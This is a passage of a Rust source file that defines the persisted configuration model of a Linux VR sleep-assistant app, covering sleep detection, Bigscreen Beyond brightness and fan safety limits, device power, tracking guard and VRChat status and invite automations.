// The shared, persisted configuration model — the single source of truth both
// the overlay (toggles) and the desktop app (full value editing) operate on.
//
// Stored at <XDG config>/nemurixr/config.json. `#[serde(default)]` everywhere
// so older files keep loading as fields are added. Feature `enabled` booleans
// are what the in-headset overlay flips; the desktop edits the detailed values.
use std::{env, fs, path::Path};

use serde::{Deserialize, Serialize};

#[derive(Clone, Serialize, Deserialize)]
#[serde(default)]
pub struct Config {
    /// Suppress game controller input while pointing at overlay panels.
    pub block_game_input: bool,
    /// Auto-launch the in-headset overlay when a Monado VR session starts.
    pub auto_launch_overlay: bool,
    /// Closing the desktop window hides it to the tray (automations keep
    /// running); off = closing quits.
    pub close_to_tray: bool,
    /// Start hidden in the tray. Only honoured while `close_to_tray` is on.
    pub start_minimized: bool,
    /// Ask GitHub for a newer release when the app starts. Opt-in (off by
    /// default): the check is a network request to a third party.
    pub check_for_updates: bool,
    pub sleep: SleepConfig,
    pub brightness: BrightnessConfig,
    pub audio: AudioConfig,
    pub vrchat: VrchatConfig,
    pub osc: OscConfig,
    pub commands: CommandsConfig,
    pub safety_net: SafetyNetConfig,
    /// Per-phase GPU power settings (render scale, frame-rate cap, refresh
    /// rate) applied through `vrctl`. Off by default.
    pub performance: PerformanceConfig,
    /// Display color temperature and Bigscreen Beyond safety limits (global:
    /// not part of night profiles).
    pub headset: HeadsetConfig,
    /// Turn controllers / trackers with a low battery off while asleep
    /// (global: not part of night profiles; desktop-only).
    pub device_power: DevicePowerConfig,
    /// Play a recorded pose for a headset / controller / tracker that slipped
    /// or lost tracking while asleep (global: not part of night profiles; the
    /// overlay may flip the switch).
    pub tracking_guard: TrackingGuardConfig,
    /// Night profiles: named bundles of the social settings (who can join you,
    /// how your status follows the room, join sounds) to pick from at bedtime.
    pub profiles: Vec<NightProfile>,
    /// Sandboxed event scripts (desktop-only; see `scripting`).
    pub scripting: crate::scripting::ScriptingConfig,
    // There is deliberately no stored file path: a path field that could be
    // deserialized (e.g. from a config received over IPC or a hand-edited file)
    // would let whoever supplies the JSON choose where `save()` writes. `save()`
    // always writes to `config_path()`.
}

// ---- Sleep mode -----------------------------------------------------------

#[derive(Clone, PartialEq, Serialize, Deserialize)]
#[serde(default)]
pub struct SleepConfig {
    /// Enable the time-based schedule.
    pub schedule_enabled: bool,
    /// "HH:MM" local time to enter sleep mode (empty = unset).
    pub sleep_at: String,
    /// "HH:MM" local time to wake (empty = unset).
    pub wake_at: String,

    // ---- motion-based sleep detection ----
    /// Enter sleep automatically after the headset stays still.
    pub detection_enabled: bool,
    /// Watch always (true), or only inside the detect_start..detect_end window.
    pub detection_always: bool,
    /// "HH:MM" detection-window start (used when not `detection_always`).
    pub detect_start: String,
    /// "HH:MM" detection-window end.
    pub detect_end: String,
    /// How forgiving stillness detection is.
    pub detection_sensitivity: Sensitivity,
    /// Minutes of stillness before the (cancelable) sleep countdown.
    pub detection_minutes: u32,

    // ---- optional sleep-pose calibration ----
    /// Calibrated sleep poses. Empty = uncalibrated => stillness alone triggers;
    /// when non-empty the head must also be near one of these poses.
    #[serde(default, deserialize_with = "de_sleep_poses")]
    pub detection_poses: Vec<SleepPose>,
    /// Max angle (degrees) from a calibrated pose that still counts as "in pose".
    pub detection_pose_tolerance: u32,

    /// Gentle wake-up routine at the scheduled wake time.
    pub wake: WakeConfig,
}

/// A gradual wake-up: ramp brightness back up (a "sunrise") and optionally play
/// an alarm sound at the end. Triggered by the schedule's wake time.
#[derive(Clone, PartialEq, Serialize, Deserialize)]
#[serde(default)]
pub struct WakeConfig {
    /// Auto-wake at the scheduled wake time. Brightness eases in using the
    /// brightness config's wake fade time (`on_wake.transition_seconds`), same as
    /// a manual wake.
    pub enabled: bool,
    /// Play an alarm sound once you've woken.
    pub alarm_enabled: bool,
    /// Alarm sound file ("" = bundled default chime).
    pub alarm_sound: String,
}

/// One calibrated sleep pose: a user label plus the head-local gravity vector
/// (yaw-invariant) used to recognise the posture.
#[derive(Clone, PartialEq, Serialize, Deserialize)]
pub struct SleepPose {
    pub name: String,
    pub gravity: [f32; 3],
}

/// Accept both the new `{name, gravity}` shape and the old bare `[x,y,z]` shape
/// (pre-naming configs), so existing calibrations keep loading.
fn de_sleep_poses<'de, D>(d: D) -> Result<Vec<SleepPose>, D::Error>
where
    D: serde::Deserializer<'de>,
{
    #[derive(Deserialize)]
    #[serde(untagged)]
    enum Compat {
        New { name: String, gravity: [f32; 3] },
        Old([f32; 3]),
    }
    let raw = Vec::<Compat>::deserialize(d)?;
    Ok(raw
        .into_iter()
        .enumerate()
        .map(|(i, c)| match c {
            Compat::New { name, gravity } => SleepPose { name, gravity },
            Compat::Old(gravity) => SleepPose { name: format!("Pose {}", i + 1), gravity },
        })
        .collect())
}

#[derive(Clone, Copy, PartialEq, Eq, Serialize, Deserialize, Default)]
#[serde(rename_all = "snake_case")]
pub enum Sensitivity {
    Low,
    #[default]
    Medium,
    High,
}

// ---- Brightness & fans ----------------------------------------------------

#[derive(Clone, PartialEq, Serialize, Deserialize)]
#[serde(default)]
pub struct BrightnessConfig {
    /// Apply brightness/fan changes on phase transitions.
    pub enabled: bool,
    pub on_wake: BrightnessLevel,
    pub on_prepare: BrightnessLevel,
    pub on_sleep: BrightnessLevel,
}

#[derive(Clone, PartialEq, Copy, Serialize, Deserialize)]
#[serde(default)]
pub struct BrightnessLevel {
    /// Panel brightness %. On the Bigscreen Beyond this is OyasumiVR's Beyond
    /// scale (10 % darkest, 100 % = official full, up to the safety limit in
    /// `HeadsetConfig::beyond`); with libmonado 0–100 %.
    pub brightness: u8,
    /// 0–100 % fan speed (Bigscreen Beyond only; ignored otherwise).
    pub fan: u8,
    /// Seconds to fade into this level (0 = instant).
    pub transition_seconds: u32,
}

// ---- Headset: color temperature + Bigscreen Beyond safety ------------------

/// Display color temperature (applied by the NemuriXR Monado build's
/// compositor as an RGB gain) and the Bigscreen Beyond's safety limits, which
/// follow OyasumiVR's. Global settings: night profiles neither carry nor
/// change them.
#[derive(Clone, PartialEq, Serialize, Deserialize)]
#[serde(default)]
pub struct HeadsetConfig {
    /// The current color temperature in Kelvin (1000–10000; 6600 = neutral).
    /// Set by the quick controls and by sleep-phase fades, and re-applied
    /// whenever Monado (re)connects. Owned by the engine: a config saved from
    /// the desktop UI or sent by the overlay never overwrites it.
    pub color_temperature: u32,
    /// Per-phase color temperature for the brightness automation (`None` =
    /// leave it alone). Fades along with that phase's brightness.
    pub cct_on_wake: Option<u32>,
    pub cct_on_prepare: Option<u32>,
    pub cct_on_sleep: Option<u32>,
    pub beyond: BeyondSafetyConfig,
}

impl HeadsetConfig {
    /// The color temperature target of `phase`, if it has one.
    pub fn cct_for(&self, phase: crate::SleepPhase) -> Option<u32> {
        match phase {
            crate::SleepPhase::Awake => self.cct_on_wake,
            crate::SleepPhase::Prepare => self.cct_on_prepare,
            crate::SleepPhase::Sleep => self.cct_on_sleep,
        }
    }
}

impl Default for HeadsetConfig {
    fn default() -> Self {
        Self {
            color_temperature: crate::color_temperature::NEUTRAL_KELVIN,
            cct_on_wake: None,
            cct_on_prepare: None,
            cct_on_sleep: None,
            beyond: BeyondSafetyConfig::default(),
        }
    }
}

/// Bigscreen Beyond limits, as OyasumiVR enforces them. Brightness is in
/// OyasumiVR's Beyond percent: 10 % = darkest, 100 % = the official driver's
/// full brightness, above 100 % = overdrive, above 150 % = beyond what the
/// manufacturer supports.
#[derive(Clone, PartialEq, Serialize, Deserialize)]
#[serde(default)]
pub struct BeyondSafetyConfig {
    /// Keep the fan at 40 % or more ("Limit to safe fan speeds").
    pub limit_fan_speed: bool,
    /// Keep brightness at 150 % or less ("Limit to safe brightness levels").
    pub limit_brightness: bool,
    /// The highest brightness NemuriXR sets: 100–150 %, or up to 237 % with
    /// `limit_brightness` off.
    pub max_brightness: u8,
    /// Hold the fan at 100 % while brightness is above 100 % ("Overdrive fan
    /// safety").
    pub overdrive_fan_safety: bool,
}

impl Default for BeyondSafetyConfig {
    fn default() -> Self {
        Self { limit_fan_speed: true, limit_brightness: true, max_brightness: 150, overdrive_fan_safety: true }
    }
}

// ---- Low battery: controllers / trackers off while asleep -----------------

/// While you sleep, turn off the wireless controllers and trackers whose
/// battery is low: at `battery_percent` once you have been asleep for
/// `min_sleep_minutes`, and at `critical_percent` at any time while asleep.
/// See `crate::device_power` for the rules and the ranges. Needs the NemuriXR
/// Monado build (libmonado 1.16). Off by default.
#[derive(Clone, PartialEq, Serialize, Deserialize)]
#[serde(default)]
pub struct DevicePowerConfig {
    pub enabled: bool,
    /// Turn off hand controllers.
    pub controllers: bool,
    /// Turn off body trackers.
    pub trackers: bool,
    /// A battery at or below this percent is low (1–50): the device is turned
    /// off once you have been asleep for `min_sleep_minutes`.
    pub battery_percent: u8,
    /// A battery at or below this percent is turned off without waiting for
    /// `min_sleep_minutes` (0–50; 0 = never before the delay; never above
    /// `battery_percent`).
    pub critical_percent: u8,
    /// A low device is left on until you have been asleep this many minutes
    /// (0–720; 0 = as soon as a battery is low).
    pub min_sleep_minutes: u32,
    /// Devices that are turned off keep their last pose for the game (Monado's
    /// "hold pose when off"), so your avatar stays as it was. Off = they are
    /// reported untracked and the game takes over. Monado's mode is set to
    /// this right before a device is turned off.
    pub hold_pose: bool,
}

impl Default for DevicePowerConfig {
    fn default() -> Self {
        Self {
            enabled: false,
            controllers: true,
            trackers: true,
            battery_percent: crate::device_power::DEFAULT_BATTERY_PERCENT,
            critical_percent: crate::device_power::DEFAULT_CRITICAL_PERCENT,
            min_sleep_minutes: crate::device_power::DEFAULT_MIN_SLEEP_MINUTES,
            hold_pose: true,
        }
    }
}

// ---- Tracking guard (a recorded pose for a device that slipped) -----------

/// Keep the avatar lying as you fell asleep. When sleep mode starts NemuriXR
/// waits `start_delay_secs`, plays a small sound, waits `settle_secs` and
/// records where the headset, controllers and trackers are for `record_secs`.
/// A device that then stays further from its recording than its body part's
/// limits for `hold_after_secs` is given its recorded movement instead, until
/// it is back in range or any device moves fast. See `crate::tracking_guard`.
/// Needs the NemuriXR Monado build (libmonado 1.17). Off by default.
#[derive(Clone, PartialEq, Serialize, Deserialize)]
#[serde(default)]
pub struct TrackingGuardConfig {
    pub enabled: bool,
    /// Seconds between sleep mode starting and the sound (0–3600).
    pub start_delay_secs: u32,
    /// Seconds between the sound and the start of the recording (0–60).
    pub settle_secs: u32,
    /// Length of the recording in seconds (10–600).
    pub record_secs: u32,
    /// Play a small sound before the recording (and a second one after it).
    pub sound: bool,
    /// Volume of those sounds in percent (5–100).
    pub sound_volume: u8,
    /// A device is given its recording once it has been out of its limits (or
    /// untracked) for this many seconds (1–600).
    pub hold_after_secs: u32,
    pub head: GuardLimit,
    pub hands: GuardLimit,
    pub hips: GuardLimit,
    pub legs: GuardLimit,
    /// A device moving at least this fast (cm/s, 5–500) ...
    pub release_speed_cm_s: u32,
    /// ... or turning at least this fast (degrees/s, 10–720) ...
    pub release_turn_deg_s: u32,
    /// ... for this long (ms, 100–3000) gives every device back.
    pub release_after_ms: u32,
    /// Which body part a tracker is on, by serial. A tracker that isn't
    /// listed is `Auto`.
    pub tracker_roles: std::collections::BTreeMap<String, TrackerRole>,
    /// Limits calibrated for the ways you lie (on your back, on a side, ...).
    /// A recording uses the ones of the position that is closest to how you
    /// lay in it (`Lying`); `head` / `hands` / `hips` / `legs` above are the
    /// limits while there is none, and say which body parts are guarded at
    /// all. Written by the calibration.
    pub positions: Vec<GuardPosition>,
}

/// How you lie, as the devices tell it: world-down in the headset's own frame
/// and in the hip tracker's. Which way you face changes neither. With a hip
/// tracker the body counts for more than the head, so turning only the head
/// while lying on the back is still lying on the back.
#[derive(Clone, Copy, PartialEq, Debug, Default, Serialize, Deserialize)]
#[serde(default)]
pub struct Lying {
    /// The headset's tilt, if it was tracked.
    pub head: Option<[f32; 3]>,
    /// The hip tracker's tilt, if there is one and it was tracked. It depends
    /// on how the tracker is worn: calibrate again after strapping it on
    /// differently.
    pub hip: Option<[f32; 3]>,
}

/// The limits calibrated for one way of lying.
#[derive(Clone, PartialEq, Debug, Serialize, Deserialize)]
#[serde(default)]
pub struct GuardPosition {
    pub name: String,
    /// How you lay when this was calibrated.
    pub lying: Lying,
    pub head: GuardRange,
    pub hands: GuardRange,
    pub hips: GuardRange,
    pub legs: GuardRange,
}

impl Default for GuardPosition {
    fn default() -> Self {
        let r = GuardRange::default();
        Self { name: String::new(), lying: Lying::default(), head: r, hands: r, hips: r, legs: r }
    }
}

/// How far from its recording a body part's devices may be, in one position.
#[derive(Clone, Copy, PartialEq, Eq, Debug, Serialize, Deserialize)]
#[serde(default)]
pub struct GuardRange {
    /// Centimetres (1–200).
    pub distance_cm: u32,
    /// Degrees turned (1–180).
    pub angle_deg: u32,
}

impl Default for GuardRange {
    fn default() -> Self {
        Self { distance_cm: 20, angle_deg: 45 }
    }
}

/// How far from its recording a body part's devices may be.
#[derive(Clone, Copy, PartialEq, Eq, Debug, Serialize, Deserialize)]
#[serde(default)]
pub struct GuardLimit {
    /// Off = the devices on this body part always track.
    pub enabled: bool,
    /// Centimetres (1–200).
    pub distance_cm: u32,
    /// Degrees turned (1–180).
    pub angle_deg: u32,
}

impl Default for GuardLimit {
    fn default() -> Self {
        Self { enabled: true, distance_cm: 20, angle_deg: 45 }
    }
}

/// The body part a tracker is on.
#[derive(Clone, Copy, PartialEq, Eq, Debug, Default, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum TrackerRole {
    /// Told from where it lies: within about a metre of the headset = hips,
    /// further away = a leg.
    #[default]
    Auto,
    Hips,
    Legs,
}

impl Default for TrackingGuardConfig {
    fn default() -> Self {
        use crate::tracking_guard as g;
        Self {
            enabled: false,
            start_delay_secs: g::DEFAULT_START_DELAY_SECS,
            settle_secs: g::DEFAULT_SETTLE_SECS,
            record_secs: g::DEFAULT_RECORD_SECS,
            sound: true,
            sound_volume: g::DEFAULT_SOUND_VOLUME,
            hold_after_secs: g::DEFAULT_HOLD_AFTER_SECS,
            head: GuardLimit { enabled: true, distance_cm: 15, angle_deg: 35 },
            hands: GuardLimit { enabled: true, distance_cm: 25, angle_deg: 60 },
            hips: GuardLimit { enabled: true, distance_cm: 15, angle_deg: 30 },
            legs: GuardLimit { enabled: true, distance_cm: 25, angle_deg: 45 },
            release_speed_cm_s: g::DEFAULT_RELEASE_SPEED_CM_S,
            release_turn_deg_s: g::DEFAULT_RELEASE_TURN_DEG_S,
            release_after_ms: g::DEFAULT_RELEASE_AFTER_MS,
            tracker_roles: std::collections::BTreeMap::new(),
            positions: Vec::new(),
        }
    }
}

// ---- Performance (GPU power while asleep) ---------------------------------

/// Lower the render resolution and frame rate (and optionally the refresh
/// rate) while asleep to cut GPU power. Applied via the `vrctl` helper CLI on
/// phase transitions; see `crate::perf` for the ranges and ordering.
#[derive(Clone, PartialEq, Serialize, Deserialize, Default)]
#[serde(default)]
pub struct PerformanceConfig {
    pub enabled: bool,
    /// Absolute path to `vrctl` ("" = look it up on `$PATH`, then
    /// `~/.local/bin/vrctl`). Desktop-only; not part of a night profile.
    pub vrctl_path: String,
    pub on_wake: PerformanceLevel,
    pub on_prepare: PerformanceLevel,
    pub on_sleep: PerformanceLevel,
}

/// One phase's performance targets. Each `None` = don't change it.
#[derive(Clone, Copy, PartialEq, Eq, Debug, Serialize, Deserialize, Default)]
#[serde(default)]
pub struct PerformanceLevel {
    /// Render resolution scale, 10–500 % (`perf::RENDER_SCALE_PERCENT`).
    pub render_scale_percent: Option<u32>,
    /// Frame-rate divisor: 1 = full, 2 = half, 3 = a third.
    pub fps_divisor: Option<u32>,
    /// Display refresh rate in Hz (e.g. 75 or 90).
    pub refresh_hz: Option<u32>,
}

// ---- Commands (run a script/app per phase) --------------------------------

#[derive(Clone, PartialEq, Serialize, Deserialize, Default)]
#[serde(default)]
pub struct CommandsConfig {
    /// Run the per-phase commands on phase transitions.
    pub enabled: bool,
    /// Shell command lines (run via `sh -c`); empty = nothing for that phase.
    pub on_wake: String,
    pub on_prepare: String,
    pub on_sleep: String,
}

// ---- Auto-sleep safety net ------------------------------------------------

/// Actions that run ONLY when sleep was triggered automatically (by motion
/// detection) — for when you doze off without setting yourself up. A manual
/// sleep toggle never triggers these.
#[derive(Clone, PartialEq, Serialize, Deserialize)]
#[serde(default)]
pub struct SafetyNetConfig {
    pub enabled: bool,
    /// Apply your VRChat sleeping-pose set (from `vrchat.sleeping_pose`).
    pub pose: bool,
    /// Skip the pose if FBT trackers are connected (you're posed already).
    pub pose_skip_if_trackers: bool,
    /// Re-pose even if you've already locked yourself in place (GoGo's
    /// `Go/Stationary`) (default off: leave it).
    pub pose_override_existing: bool,
    /// Mute your VRChat mic in-game (OSC).
    pub mute_ingame: bool,
    /// Mute the microphone device (PipeWire/PulseAudio).
    pub mute_device: bool,
}

impl Default for SafetyNetConfig {
    fn default() -> Self {
        Self {
            enabled: false,
            pose: true,
            pose_skip_if_trackers: true,
            pose_override_existing: false,
            mute_ingame: false,
            mute_device: true,
        }
    }
}

// ---- Audio volume ---------------------------------------------------------

#[derive(Clone, PartialEq, Serialize, Deserialize)]
#[serde(default)]
pub struct AudioConfig {
    /// Apply audio changes on phase transitions.
    pub enabled: bool,
    pub on_wake: AudioLevel,
    pub on_prepare: AudioLevel,
    pub on_sleep: AudioLevel,
}

/// Per-phase audio settings. The output device is whichever one VRChat is
/// currently playing to (auto-detected); the default device is used as a
/// fallback. Same for the microphone (the device VRChat captures from).
#[derive(Clone, PartialEq, Copy, Serialize, Deserialize)]
#[serde(default)]
pub struct AudioLevel {
    /// Set the output device's volume on this phase.
    pub set_volume: bool,
    /// 0–100 % output volume.
    pub volume: u8,
    /// Change the microphone mute state on this phase.
    pub set_mic: bool,
    /// Mute (true) / unmute (false) the mic on this phase.
    pub mic_muted: bool,
}

// ---- VRChat ---------------------------------------------------------------

#[derive(Clone, PartialEq, Serialize, Deserialize, Default)]
#[serde(default)]
pub struct VrchatConfig {
    /// Override the VRChat log directory (empty = auto-detect the Proton prefix).
    pub log_dir: String,
    pub auto_accept: AutoAcceptConfig,
    pub join_notifications: JoinNotifyConfig,
    pub status_automations: StatusConfig,
    pub sleeping_pose: SleepingPoseConfig,
    /// Per-phase VRChat status + description (Awake / Prepare / Sleep).
    pub sleep_status: SleepStatusConfig,
    /// Reply to invites / invite requests with a message while asleep.
    pub sleep_auto_reply: SleepAutoReplyConfig,
}

/// While asleep, send OSC to lie your avatar in the direction you're physically
/// lying (back/front/left/right), via a preset (GoGo Loco, …) or custom OSC.
/// Reuses the OSC target (host/port/OSCQuery) from `OscConfig`.
#[derive(Clone, PartialEq, Serialize, Deserialize, Default)]
#[serde(default)]
pub struct SleepingPoseConfig {
    pub enabled: bool,
    /// UI hint for which preset is loaded ("gogo_loco" | "gorone" | "custom").
    pub preset: String,
    /// Lock the avatar's feet so it doesn't slide when the pose changes.
    pub lock_feet: bool,
    pub on_back: Vec<OscMessage>,
    pub on_front: Vec<OscMessage>,
    pub on_left: Vec<OscMessage>,
    pub on_right: Vec<OscMessage>,
    pub foot_lock: Vec<OscMessage>,
    pub foot_unlock: Vec<OscMessage>,
}

#[derive(Clone, Copy, PartialEq, Eq, Serialize, Deserialize, Default)]
#[serde(rename_all = "snake_case")]
pub enum ListMode {
    #[default]
    Whitelist,
    Blacklist,
}

#[derive(Clone, PartialEq, Serialize, Deserialize)]
#[serde(default)]
pub struct AutoAcceptConfig {
    pub enabled: bool,
    pub list_mode: ListMode,
    /// VRChat user ids on the white/blacklist.
    pub player_ids: Vec<String>,
    pub only_when_sleep: bool,
    pub max_players_enabled: bool,
    /// Only auto-accept when fewer than this many players are in the world
    /// (includes yourself).
    pub max_players: u32,
    /// Send one of your VRChat invite-message templates when accepting.
    pub invite_message_enabled: bool,
    /// Which invite-message slot (0–11) to send (preferred, like the replies'
    /// slots).
    pub invite_message_slot: u32,
    /// The text the invite message should say (normalized, see
    /// [`normalize_invite_message`]). Before each accept the slot is checked
    /// against it and repaired if it changed. Empty (configs from before this
    /// existed) = send `invite_message_slot` as it is, unchecked.
    pub invite_message_text: String,
    /// Send a decline message to requests that are NOT auto-accepted.
    pub decline_message_enabled: bool,
    /// Which request-response slot (0–11) to send when declining.
    pub decline_message_slot: u32,
    /// The text the decline message should say (normalized, see
    /// [`normalize_invite_message`]). Before each decline the slot is checked
    /// against it and repaired if it changed. Empty (configs from before this
    /// existed) = send `decline_message_slot` as it is, unchecked.
    pub decline_message_text: String,
}

#[derive(Clone, PartialEq, Serialize, Deserialize)]
#[serde(default)]
pub struct JoinNotifyConfig {
    pub enabled: bool,
    /// Sound file to play on join (empty = none / default).
    pub join_sound: String,
    pub leave_sound: String,
    /// Only notify when you were alone before the join / are alone after the leave.
    pub only_when_alone: bool,
    pub only_when_sleep: bool,
    /// Only notify for players on your VRChat friends list (needs sign-in; when
    /// signed out it can't filter, so it notifies for everyone).
    pub friends_only: bool,
}

#[derive(Clone, Copy, PartialEq, Eq, Debug, Serialize, Deserialize, Default)]
#[serde(rename_all = "snake_case")]
pub enum VrcStatus {
    JoinMe,
    #[default]
    Active,
    AskMe,
    Busy,
}

#[derive(Clone, PartialEq, Serialize, Deserialize)]
#[serde(default)]
pub struct StatusConfig {
    pub enabled: bool,
    /// Player count at/above which the "busy" status is used.
    pub player_limit: u32,
    pub below_status: VrcStatus,
    pub at_or_above_status: VrcStatus,
    pub only_when_sleep: bool,
}

impl VrcStatus {
    /// The value VRChat's API uses (`PUT /users/{id}` `status`).
    pub fn api_str(self) -> &'static str {
        match self {
            VrcStatus::JoinMe => "join me",
            VrcStatus::Active => "active",
            VrcStatus::AskMe => "ask me",
            VrcStatus::Busy => "busy",
        }
    }

    /// Parse VRChat's API value (`"offline"` and unknown values → `None`).
    pub fn from_api(s: &str) -> Option<Self> {
        match s {
            "join me" => Some(VrcStatus::JoinMe),
            "active" => Some(VrcStatus::Active),
            "ask me" => Some(VrcStatus::AskMe),
            "busy" => Some(VrcStatus::Busy),
            _ => None,
        }
    }
}

// ---- Sleep status (status per sleep phase) --------------------------------

/// VRChat's limit on the status description, in characters.
pub const STATUS_DESCRIPTION_MAX: usize = 32;

/// Make a status description acceptable to VRChat: control characters
/// (newlines, tabs, …) dropped, surrounding whitespace trimmed, and cut to
/// [`STATUS_DESCRIPTION_MAX`] characters.
pub fn sanitize_status_description(s: &str) -> String {
    let cleaned: String = s.chars().filter(|c| !c.is_control()).collect();
    cleaned.trim().chars().take(STATUS_DESCRIPTION_MAX).collect::<String>().trim_end().to_string()
}

/// True when `s` is already what [`sanitize_status_description`] would make of it.
pub fn status_description_is_valid(s: &str) -> bool {
    sanitize_status_description(s) == s
}

/// Which automation decides your status when both want to set it.
#[derive(Clone, Copy, PartialEq, Eq, Debug, Serialize, Deserialize, Default)]
#[serde(rename_all = "snake_case")]
pub enum StatusPriority {
    /// A status set for the current sleep phase wins; the player-count
    /// automation only decides in phases that leave the status unchanged.
    #[default]
    SleepWins,
    /// The player-count automation wins whenever it's active (in a world, and
    /// in its "only when sleep mode" window); the phase status fills in otherwise.
    PlayerCountWins,
}

/// One phase's status target. Each `None` = leave it unchanged.
#[derive(Clone, PartialEq, Eq, Debug, Serialize, Deserialize, Default)]
#[serde(default)]
pub struct PhaseStatus {
    pub status: Option<VrcStatus>,
    /// Status description (≤ 32 characters; sanitized before it's sent).
    /// `Some("")` clears it.
    pub description: Option<String>,
}

/// Switch your VRChat status (and its description) as you fall asleep and
/// wake up — e.g. Busy · "Sleeping zzz" while asleep.
#[derive(Clone, PartialEq, Serialize, Deserialize, Default)]
#[serde(default)]
pub struct SleepStatusConfig {
    pub enabled: bool,
    pub on_wake: PhaseStatus,
    pub on_prepare: PhaseStatus,
    pub on_sleep: PhaseStatus,
    /// On waking, put back the status / description you had before this
    /// automation changed them (for whatever Awake leaves unchanged).
    pub restore_on_wake: bool,
    pub priority: StatusPriority,
}

impl SleepStatusConfig {
    pub fn for_phase(&self, phase: crate::SleepPhase) -> &PhaseStatus {
        match phase {
            crate::SleepPhase::Awake => &self.on_wake,
            crate::SleepPhase::Prepare => &self.on_prepare,
            crate::SleepPhase::Sleep => &self.on_sleep,
        }
    }
}

// ---- Sleep auto-reply (answer invites while asleep) -----------------------

/// Whose invites / invite requests get the sleep auto-reply.
#[derive(Clone, Copy, PartialEq, Eq, Debug, Serialize, Deserialize, Default)]
#[serde(rename_all = "snake_case")]
pub enum ReplyAudience {
    #[default]
    Everyone,
    /// Only the listed users.
    Whitelist,
    /// Everyone except the listed users.
    Blacklist,
}

/// Highest VRChat message slot (slots are 0–11).
pub const MAX_MESSAGE_SLOT: u32 = 11;

/// The longest invite / response message, in characters (as OyasumiVR cuts it).
pub const INVITE_MESSAGE_MAX: usize = 64;

/// Normalize an invite / response message the way OyasumiVR does before it
/// looks for (or writes) a slot with that text: trimmed, every run of
/// whitespace collapsed to one space, cut to [`INVITE_MESSAGE_MAX`]
/// characters. Other control characters are dropped as well, and a space left
/// at the end by the cut is trimmed. (Mirrored by `normalizeInviteMessage` in
/// the desktop app.)
pub fn normalize_invite_message(s: &str) -> String {
    let mut out = String::new();
    let mut pending_space = false;
    for c in s.chars() {
        if c.is_whitespace() || c == '\u{feff}' {
            pending_space = !out.is_empty();
        } else if !c.is_control() {
            if pending_space {
                out.push(' ');
                pending_space = false;
            }
            out.push(c);
        }
    }
    out.chars().take(INVITE_MESSAGE_MAX).collect::<String>().trim_end().to_string()
}

/// One of the automatic replies / invites that carries a message slot.
#[derive(Clone, Copy, PartialEq, Eq, Hash, Debug, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ReplyTarget {
    /// Sleep Auto-Reply to an invite (a `response` message).
    InviteReply,
    /// Sleep Auto-Reply to an invite request (a `requestResponse` message).
    RequestReply,
    /// Auto-Accept's decline message (a `requestResponse` message).
    Decline,
    /// Auto-Accept's invite message, sent when accepting (a `message` message).
    InviteMessage,
}

impl ReplyTarget {
    pub const ALL: [ReplyTarget; 4] =
        [ReplyTarget::InviteReply, ReplyTarget::RequestReply, ReplyTarget::Decline, ReplyTarget::InviteMessage];

    /// The VRChat message type its slot belongs to (`/message/{userId}/{type}`).
    pub fn message_kind(self) -> &'static str {
        match self {
            ReplyTarget::InviteReply => "response",
            ReplyTarget::RequestReply | ReplyTarget::Decline => "requestResponse",
            ReplyTarget::InviteMessage => "message",
        }
    }

    pub fn from_name(s: &str) -> Option<Self> {
        match s {
            "invite_reply" => Some(ReplyTarget::InviteReply),
            "request_reply" => Some(ReplyTarget::RequestReply),
            "decline" => Some(ReplyTarget::Decline),
            "invite_message" => Some(ReplyTarget::InviteMessage),
            _ => None,
        }
    }
}

/// A reply's configured slot and text, as the reply should be sent.
#[derive(Clone, PartialEq, Eq, Debug)]
pub struct ReplySlotConfig {
    pub target: ReplyTarget,
    /// The preferred slot (0–11).
    pub slot: u32,
    /// The wanted text, normalized. Empty = not set: send `slot` unchecked.
    pub text: String,
    /// The reply is switched on (its feature and its own toggle).
    pub in_use: bool,
}

impl VrchatConfig {
    /// The slot + text configured for `target`.
    pub fn reply_slot(&self, target: ReplyTarget) -> ReplySlotConfig {
        let (ar, aa) = (&self.sleep_auto_reply, &self.auto_accept);
        let (slot, text, in_use) = match target {
            ReplyTarget::InviteReply => (ar.invite_reply_slot, &ar.invite_reply_text, ar.enabled && ar.reply_to_invites),
            ReplyTarget::RequestReply => (ar.request_reply_slot, &ar.request_reply_text, ar.enabled && ar.reply_to_requests),
            ReplyTarget::Decline => (aa.decline_message_slot, &aa.decline_message_text, aa.enabled && aa.decline_message_enabled),
            ReplyTarget::InviteMessage => {
                (aa.invite_message_slot, &aa.invite_message_text, aa.enabled && aa.invite_message_enabled)
            }
        };
        ReplySlotConfig { target, slot, text: normalize_invite_message(text), in_use }
    }
}

/// While asleep, answer incoming invites and invite requests with one of your
/// VRChat response messages (e.g. "Sleeping right now, talk later!"). Invite
/// requests that Auto-Accept accepts are still accepted first.
#[derive(Clone, PartialEq, Serialize, Deserialize)]
#[serde(default)]
pub struct SleepAutoReplyConfig {
    pub enabled: bool,
    /// Also reply while preparing for sleep (not just while asleep).
    pub also_when_preparing: bool,
    /// Reply to `invite` notifications (someone invites you).
    pub reply_to_invites: bool,
    /// Slot (0–11) of your `response` messages used for invites (preferred:
    /// another slot is used when it already has, or can be given, the text).
    pub invite_reply_slot: u32,
    /// The text the invite reply should say (normalized, see
    /// [`normalize_invite_message`]). Before each reply the slot is checked
    /// against it and repaired if it changed. Empty (configs from before this
    /// existed) = send `invite_reply_slot` as it is, unchecked.
    pub invite_reply_text: String,
    /// Reply to `requestInvite` notifications (someone asks you for an invite).
    pub reply_to_requests: bool,
    /// Slot (0–11) of your `requestResponse` messages used for invite
    /// requests (preferred, like `invite_reply_slot`).
    pub request_reply_slot: u32,
    /// The text the invite-request reply should say (like `invite_reply_text`).
    pub request_reply_text: String,
    pub audience: ReplyAudience,
    /// VRChat user ids for the white/blacklist.
    pub player_ids: Vec<String>,
}

impl Default for SleepAutoReplyConfig {
    fn default() -> Self {
        Self {
            enabled: false,
            also_when_preparing: false,
            reply_to_invites: true,
            invite_reply_slot: 0,
            invite_reply_text: String::new(),
            reply_to_requests: true,
            request_reply_slot: 0,
            request_reply_text: String::new(),
            audience: ReplyAudience::Everyone,
            player_ids: Vec::new(),
        }
    }
}

impl SleepAutoReplyConfig {
    /// Replying in this phase?
    pub fn active_in(&self, phase: crate::SleepPhase) -> bool {
        self.enabled
            && match phase {
                crate::SleepPhase::Sleep => true,
                crate::SleepPhase::Prepare => self.also_when_preparing,
                crate::SleepPhase::Awake => false,
            }
    }

    /// Does `user_id` get the reply under the audience setting?
    pub fn includes(&self, user_id: &str) -> bool {
        let listed = self.player_ids.iter().any(|id| id == user_id);
